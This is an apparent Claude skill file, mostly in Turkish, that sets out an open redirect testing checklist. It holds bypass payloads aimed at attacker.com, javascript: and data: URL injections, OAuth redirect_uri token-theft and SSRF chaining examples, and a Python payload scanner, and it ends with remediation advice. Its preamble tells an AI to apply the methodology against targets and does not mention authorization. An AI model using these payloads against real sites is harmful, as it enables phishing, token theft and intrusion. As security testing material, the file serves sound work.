---
name: offensive-open-redirect
description: "Open redirect zafiyeti test kontrol listesi: parametre tespiti, bypass teknikleri (URL kodlama, çift eğik çizgi, CRLF injection, protokol işleyicileri), OAuth/SSRF ile zincirleme ve etki yükseltme yolları. Web uygulaması testleri ve bug bounty çalışmaları için open redirect keşfinde kullanılır."
---
## Instructions for Claude

Bu skill aktifken:
1. Aşağıdaki metodolojinin tamamını operasyonel kontrol listen olarak yükle ve uygula
2. Kullanıcı aksini belirtmedikçe adımları sırayla takip et
3. Her tekniğin mevcut hedef/bağlam için uygunluğunu değerlendir
4. Kontrol listesinde tamamlanan maddeleri takip et
5. Bulgulara göre sonraki adımları öner

---

## Tam Metodoloji

# Open Redirect (Açık Yönlendirme) Zafiyetleri

## Kısayol

- Yönlendirme URL parametrelerini ara. Bunlar parametre tabanlı open redirect'e karşı zafiyetli olabilir.
- Referer tabanlı yönlendirme yapan sayfaları ara. Bunlar referer tabanlı open redirect adaylarıdır.
- Bulduğun sayfaları ve parametreleri open redirect açısından test et.
- Sunucu open redirect'i engelliyorsa, yukarıda geçen koruma bypass tekniklerini dene.
- Bulduğun open redirect'i diğer bug zincirlerin içinde nasıl kullanabileceğini düşün.

## Mekanizmalar

Open redirect zafiyetleri, web uygulamaları yönlendirme için kullanılan kullanıcı kaynaklı URL'leri yetersiz doğruladığında ortaya çıkar. Bu zafiyetler, saldırganın meşru görünen fakat kurbanı zararlı sitelere yönlendiren bağlantılar üretmesini sağlar. Sömürüldüğünde kurban önce güvenilir bir domaine bağlanır, böylece zararlı bağlantı meşru görünüm kazanır; ardından saldırgan kontrolündeki hedefe yönlendirilir.

```mermaid
sequenceDiagram
    participant Victim
    participant TrustedSite
    participant AttackerSite

    Victim->>TrustedSite: Click malicious link<br/>trusted.com/redirect?url=evil.com
    Note over TrustedSite: Inadequate URL validation
    TrustedSite->>Victim: HTTP 302 Redirect to evil.com
    Victim->>AttackerSite: Automatic redirect
    AttackerSite->>Victim: Malicious content
```

Open redirect'e yol açan temel teknik kusurlar:

- **Yetersiz URL Doğrulaması**: Yönlendirme hedefinin usulünce doğrulanmaması
- **Hatalı Allowlist Uygulaması**: Bypass edilebilen kusurlu doğrulama mantığı
- **Yetersiz Temizleme (Sanitization)**: Özel karakterlerin veya kodlamanın yanlış işlenmesi
- **İstemci Tarafı Girdisine Güvenme**: Yönlendirme için kullanıcı kaynaklı parametrelerin doğrulama yapılmadan kullanılması

### Notlar

- Tarayıcılar `javascript:` navigasyonlarını çapraz-uygulama (cross-origin) bağlamlarda daha sıkı kısıtlar; ancak birçok uygulama yönlendirmeleri istemciye iletir. 3xx döndürmeden önce sunucu tarafında doğrula.
- OAuth/SSO yığınları giderek tam `redirect_uri` eşleşmesi istiyor; kısmi/yol-bazlı allowlist'leri ve büyük/küçük harf-kodlama uyumsuzluklarını test et.
- Mobil deep linkler: open redirect'ler uygulama bağlantısı ele geçirmeye yükseltilebilir; Android'de `intent:` URL'lerini ve iOS universal link fallback'lerini test et.

### Modern Tarayıcı Davranışları

- **Chrome 120+ Kısıtlamaları**: Çapraz-site yönlendirmelere karşı artırılmış koruma; uygulama belirli yönlendirme zincirlerine dayanıyorsa test et
- **SameSite Cookie Etkileri**: Varsayılan `SameSite=Lax` yönlendirme akışlarını etkiler; kimlik doğrulama durumunun korunmasını test et
- **Referrer-Policy Etkisi**: `no-referrer` veya `strict-origin` yönlendirme tespitini bozabilir; loglama/analitik bağımlılıklarını test et
- **COOP/COEP Başlıkları**: Cross-Origin-Opener-Policy popup tabanlı OAuth akışlarını bozabilir
- **Fenced Frames**: Yeni iframe alternatifi, izole bağlamlarda yönlendirme zincirlerini etkiler

Open redirect'ler çeşitli uygulama desenlerinde bulunabilir:

- **URL Parametre Yönlendirmeleri**: Açık yönlendirme parametreleri (ör. `?redirect=`, `?url=`, `?next=`)
- **Yol Tabanlı Yönlendirmeler**: Yönlendirme tetikleyen URL yolları (ör. `/redirect/https://example.com`)
- **Referer Tabanlı Yönlendirmeler**: HTTP Referer başlığına dayanan yönlendirmeler
- **Kimlik Doğrulama Sonrası Yönlendirmeler**: Giriş veya kimlik doğrulama akışları sonrasındaki dönüş URL'leri
- **URL Kısaltıcılar**: Genişletilmiş URL'lere yönlendiren servisler
- **Framework Yönlendirici Endpoint'leri**: Web framework'lerindeki adanmış yönlendirme işlevleri

## Hunt

### Open Redirect Zafiyetlerinin Tespiti

#### Hedef Keşfi

1. **Yönlendirme Parametrelerini Tespit Et**:
   - Yaygın yönlendirme parametre adları:
     ```
     redirect, redirect_to, url, link, goto, return, returnTo, destination,
     next, checkout, checkout_url, continue, return_path, return_url,
     forward, path, redir, redirect_uri, view, img_url, image_url, load_url
     ```

2. **Yönlendirme Endpoint'lerini Bul**:
   - Sosyal giriş entegrasyonları
   - Kimlik doğrulama akışları
   - Ödeme ağ geçitleri
   - "Paylaş" işlevleri
   - URL kısaltıcılar
   - SSO uygulamaları
   - Dosya/kaynak erişim endpoint'leri

3. **Kodu ve Dokümantasyonu Ara**:
   - JavaScript içindeki yönlendirme fonksiyonlarını incele
   - Framework'e özgü yönlendirme endpoint'lerini kontrol et
   - HTTP 3xx yanıt desenlerini analiz et

#### Test Metodolojileri

1. **Temel Open Redirect Testi**:
   - Mutlak URL'lerle test et:
     ```
     https://target.com/redirect?url=https://attacker.com
     https://target.com/redirect?next=https://attacker.com
     ```
   - Protokol-göreli URL'lerle test et:
     ```
     https://target.com/redirect?url=//attacker.com
     ```
   - Göreli yol geçişiyle test et:
     ```
     https://target.com/redirect?url=/../redirect?url=https://attacker.com
     ```

2. **Referer Tabanlı Open Redirect Testi**:
   - Referer başlığına göre yönlendirme yapan sayfaları tespit et
   - Referer başlığını dışalan alan adlarına değiştir
   - Giriş/çıkış sayfalarını özel Referer değerleriyle test et

3. **OAuth Yönlendirme Testi**:
   - OAuth uygulamasının `redirect_uri` parametrelerini tespit et
   - Yetersiz doğrulama için test et:
     ```
     https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://attacker.com
     ```

## Bypass Teknikleri

```mermaid
graph TD
    subgraph "Open Redirect Bypass Techniques"
    A[Validation Bypasses] --> B[Domain Spoofing]
    A --> C[Encoding Bypasses]
    A --> D[Protocol Confusion]
    A --> E[Path-Based Bypasses]
    A --> F[Special Character Abuse]

    B --> B1["target.com.attacker.com"]
    B --> B2["attacker.com?target.com"]

    C --> C1["URL Encoding: %68%74%74%70%73..."]
    C --> C2["Double Encoding"]

    D --> D1["javascript:alert(1)"]
    D --> D2["data:text/html;base64,..."]

    E --> E1["////attacker.com"]
    E --> E2["/\/attacker.com"]

    F --> F1["target.com@attacker.com"]
    F --> F2["attacker.com#target.com"]
    end
```

### Domain Aldatma (Domain Spoofing) Teknikleri

```
https://target.com/redirect?url=https://target.com.attacker.com
https://target.com/redirect?url=https://attacker.com?target.com
https://target.com/redirect?url=https://attackertarget.com
```

### CDN/Ters Proxy Quirk'leri

- Karışık şema ayrıştırma (https;/) yukarı akışta kabul edilip aşağı akışta normalize edilebilir.
- Farklı katmanlarda (edge vs. origin) çift çözme, `%252F` tarzı bypass'a olanak tanır.
- Başlık tabanlı yönlendirmeler (X-Original-URL, X-Forwarded-Proto) hatalı yapılandırılmış proxy'ler üzerinden istismar edilebilir.

### Kodlama (Encoding) Bypass Teknikleri

```
https://target.com/redirect?url=https%3A%2F%2Fattacker.com
https://target.com/redirect?url=%68%74%74%70%73%3a%2f%2f%61%74%74%61%63%6b%65%72%2e%63%6f%6d
```

### Protokol Karışıklığı (Protocol Confusion) Bypass'leri

```
https://target.com/redirect?url=javascript:alert(document.domain)
https://target.com/redirect?url=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
https://target.com/redirect?url=https;/attacker.com
```

### Yol Tabanlı Bypass'ler

```
https://target.com/redirect?url=/\/attacker.com
https://target.com/redirect?url=////attacker.com
https://target.com/redirect?url=\/\/attacker.com/
```

### Özel Karakter İstismarı

```
https://target.com/redirect?url=https://target.com@attacker.com
https://target.com/redirect?url=https://attacker.com#target.com
https://target.com/redirect?url=https://attacker.com\@target.com
```

## Zafiyetler

### Yaygın Open Redirect Zafiyet Desenleri

#### Uygulamaya Özgü Zafiyetler

1. **Framework Yönlendirici Zafiyetleri**:
   - **Spring MVC**: `url` parametresinin yanlış işlenmesi
     ```
     /spring/login?url=https://attacker.com
     ```
   - **Laravel**: `redirect()` yardımcısında doğrulanmamış yönlendirme
     ```
     /redirect?url=https://attacker.com
     ```
   - **Express.js**: Doğrulanmamış `res.redirect()` çağrıları
     ```
     /login?redirect=https://attacker.com
     ```
   - **Next.js (App Router)**: Server Actions yönlendirme istismarı
     ```
     // Test Server Action redirect injection
     /api/action?redirect=https://attacker.com
     ```
   - **SvelteKit**: `goto()` ve `redirect()` manipülasyonu
     ```
     // Test in hooks.server.ts
     /auth/callback?redirectTo=https://attacker.com
     ```
   - **Remix**: loader/action yönlendirme injection'ı
     ```
     /login?redirectTo=https://attacker.com
     ```
   - **Astro**: API route'larında redirect()
     ```
     /api/redirect?url=https://attacker.com
     ```

2. **OAuth Uygulama Zafiyetleri**:
   - **Implicit Flow Yönlendirme**: `redirect_uri` içinde doğrulama eksikliği
     ```
     /oauth/authorize?response_type=token&redirect_uri=https://attacker.com
     ```
   - **Authorization Code Flow**: Hatalı `state` parametresi işleyişi
     ```
     /oauth/callback?code=ABC123&state=https://attacker.com
     ```

3. **Sosyal Giriş Zafiyetleri**:
   - **Facebook Login**: Doğrulanmamış `return_url` parametresi
     ```
     /login/facebook/callback?return_url=https://attacker.com
     ```
   - **Google OAuth**: Hatalı `redirect_uri` doğrulaması
     ```
     /auth/google/callback?redirect_uri=https://attacker.com
     ```

### Etki Senaryoları

```mermaid
graph LR
    subgraph "Open Redirect Impact Scenarios"
    A[Open Redirect] --> B[Phishing Attacks]
    A --> C[CSRF Augmentation]
    A --> D[Advanced Attack Chains]

    B --> B1[Domain Credibility Abuse]
    B --> B2[Context-Aware Phishing]

    C --> C1[Redirect Chaining]
    C --> C2[Login CSRF]

    D --> D1[XSS via Redirect]
    D --> D2[SSRF via Redirect]
    D --> D3[OAuth Token Theft]
    end
```

#### Phishing Saldırı Vektörleri

- **Domain Güvenilirliği İstismarı**: Güvenilir domaini phishing için kullanma
- **Session Fixation Güçlendirme**: Session fixation saldırılarıyla birleştirme
- **Bağlam Farkındalıklı Phishing**: Özgün siteden elde edilen bilgileri kullanma

#### CSRF Güçlendirme

- **Yönlendirme Zincirleme**: Çok adımlı saldırı zincirleri kurma
- **Login CSRF**: Kullanıcıyı saldırgan kontrolündeki hesaba giriş yapmaya zorlama

#### İleri Düzey Saldırı Zincirleri

- **Open Redirect Üzerinden XSS**: JavaScript URI'leriyle XSS
  ```
  https://target.com/redirect?url=javascript:alert(document.cookie)
  ```
- **Open Redirect Üzerinden SSRF**: İç servis erişimi
  ```
  https://target.com/redirect?url=http://internal-service/admin
  ```
- **OAuth Token Hırsızlığı**: `redirect_uri` manipülasyonuyla OAuth token çalma

## Metodolojiler

### Araçlar

#### Open Redirect Tespit Araçları

- **OWASP ZAP**: Open redirect tarayıcısı
- **Burp Suite**: Kör yönlendirme testleri için Collaborator
- **OpenRedireX**: Özel open redirect test aracı
- **Gxss**: Redirect XSS kontrol aracı
- **Waybackurls**: Geçmişteki yönlendirme endpoint'lerini keşfetmek için
- **Param Spider**: URL parametrelerini keşfetmek için

#### Özel Tespit Betikleri

```python
import requests
from urllib.parse import urlparse

def test_open_redirect(target_url, redirect_param, payloads):
    for payload in payloads:
        test_url = f"{target_url}{redirect_param}={payload}"
        try:
            # Disable redirects to manually check
            response = requests.get(test_url, allow_redirects=False, timeout=10)
            if response.status_code in [301, 302, 303, 307, 308]:
                location = response.headers.get('Location', '')
                parsed = urlparse(location)
                if parsed.netloc and parsed.netloc not in target_domain:
                    print(f"Potential Open Redirect: {test_url} -> {location}")
        except Exception as e:
            print(f"Error testing {test_url}: {e}")

# Target website
target_url = "https://target.com/redirect?"
target_domain = "target.com"
redirect_param = "url"

# Common bypass payloads
payloads = [
    "https://attacker.com",
    "//attacker.com",
    "https%3A%2F%2Fattacker.com",
    "/\/attacker.com",
    "https://target.com@attacker.com",
    "https://target.com.attacker.com",
    "javascript:alert(document.domain)"
]

test_open_redirect(target_url, redirect_param, payloads)
```

### Test Stratejileri

```mermaid
flowchart TD
    A[Open Redirect Testing Strategy] --> B[Discovery Phase]
    A --> C[Initial Testing]
    A --> D[Bypass Testing]
    A --> E[Exploitation]
    A --> F[Documentation]

    B --> B1[Map redirect functionality]
    B --> B2[Identify parameters]
    B --> B3[Review source code]

    C --> C1[Test basic payloads]
    C --> C2[Observe behavior]

    D --> D1[Test domain validation bypasses]
    D --> D2[Test encoding bypasses]

    E --> E1[Create PoC exploits]
    E --> E2[Chain with other vulnerabilities]

    F --> F1[Document vulnerable endpoints]
    F --> F2[Note successful bypasses]
```

#### Kapsamlı Open Redirect Test Süreci

1. **Keşif Aşaması**:
   - Tüm yönlendirme işlevlerini haritala
   - Yönlendirme parametrelerini şu yollarla tespit et:
     - Manuel test
     - Otomatik tarama (crawling)
     - Kaynak kodu incelemesi
     - Parametre keşif araçları

2. **İlk Test Aşaması**:
   - Temel payload desenlerini test et:
     ```
     ?redirect=https://attacker.com
     ?redirect=//attacker.com
     ?redirect=\/\/attacker.com
     ```
   - Yönlendirme davranışını gözle
   - Başarılı yönlendirme örneklerini belgele

3. **Bypass Test Aşaması**:
   - Tespit edilen koruma mekanizmalarına karşı test et:
     - Domain doğrulama bypass'ları
     - Kodlama bypass'ları
     - Protokol bypass'ları
     - Yol manipülasyonu bypass'ları

4. **Sömürü Aşaması**:
   - Kanıt (proof-of-concept) üret
   - Mümkünse diğer zafiyetlerle zincirle
   - Olası etki senaryolarını göster

5. **Dokümantasyon Aşaması**:
   - Zafiyetli parametreleri ve endpoint'leri belgele
   - Başarılı bypass tekniklerini not et
   - Net tekrar üretme (reproduction) adımları ver

### Gerçek Dünya Test Örnekleri

#### OAuth Yönlendirme Testi

1. OAuth uygulamasını tespit et
2. `redirect_uri` parametresini bul
3. Çeşitli `redirect_uri` değerlerini test et:
   - https://attacker.com
   - https://target.com.attacker.com
   - https://targetattacker.com
4. Yönlendirme sırasında token sızmasını kontrol et

#### Kimlik Doğrulama Sonrası Yönlendirme Testi

1. Uygulamaya kimlik doğrulaması yap
2. Giriş sonrası yönlendirmeleri tespit et
3. Yönlendirme parametrelerini farklı biçimlerle test et:
   - Mutlak URL'ler: `https://attacker.com`
   - Protokol-lü göreli URL: `//attacker.com`
   - Kodlanmış değerler: `%68%74%74%70%73%3a%2f%2f%61%74%74%61%63%6b%65%72%2e%63%6f%6d`

#### URL Kısaltıcı Testi

1. URL kısaltma işlevini tespit et
2. Zararlı URL'leri kısaltılmak üzere gönder
3. Çeşitli payload biçimlerinin kısaltılmasını test et:
   - javascript:alert(1)
   - data: URL'leri
   - Protokolsüz URL'ler: //attacker.com

## Düzeltme Önerileri

- **Usulünce Doğrulama Uygulayın**:
  - İzin verilen domainler için allowlist kullanın
  - Sunucu tarafı mantıkla doğrulayın (istemci tarafını değil)
  - Doğru doğrulama için URI ayrıştırma kütüphaneleri kullanın

- **Dolaylı Gönderim (Indirect Reference) Kullanın**:
  - Kullanıcı girdisini yönlendirmede doğrudan kullanmak yerine sunucu tarafı değerlere eşleyin
  - Örnek: Önceden onaylanmış URL'lere eşlenen sayısal ID'ler kullanın

- **Güvenli Yönlendirme Desenleri Uygulayın**:
  - Dış yönlendirmeler için uyarı sayfası oluşturun
  - Siteden çıkıldığının net göstergesini dahil edin
  - Dış navigasyonda görsel ipuçları ekleyin

- **Teknik Kontroller**:
  - Protokolü doğrulayın (yalnızca http/https)
  - Domaini bir allowlist'e karşı doğrulayın
  - Basit string kontrolü yerine tam URL ayrıştırma kullanın
  - Yönlendirme endpoint'lerinde CSRF koruması uygulayın
  - Mobil deep linklerde paket/bundle ID'leri doğrulayın ve App Links/Universal Links doğrulamasını zorunlu kılın.

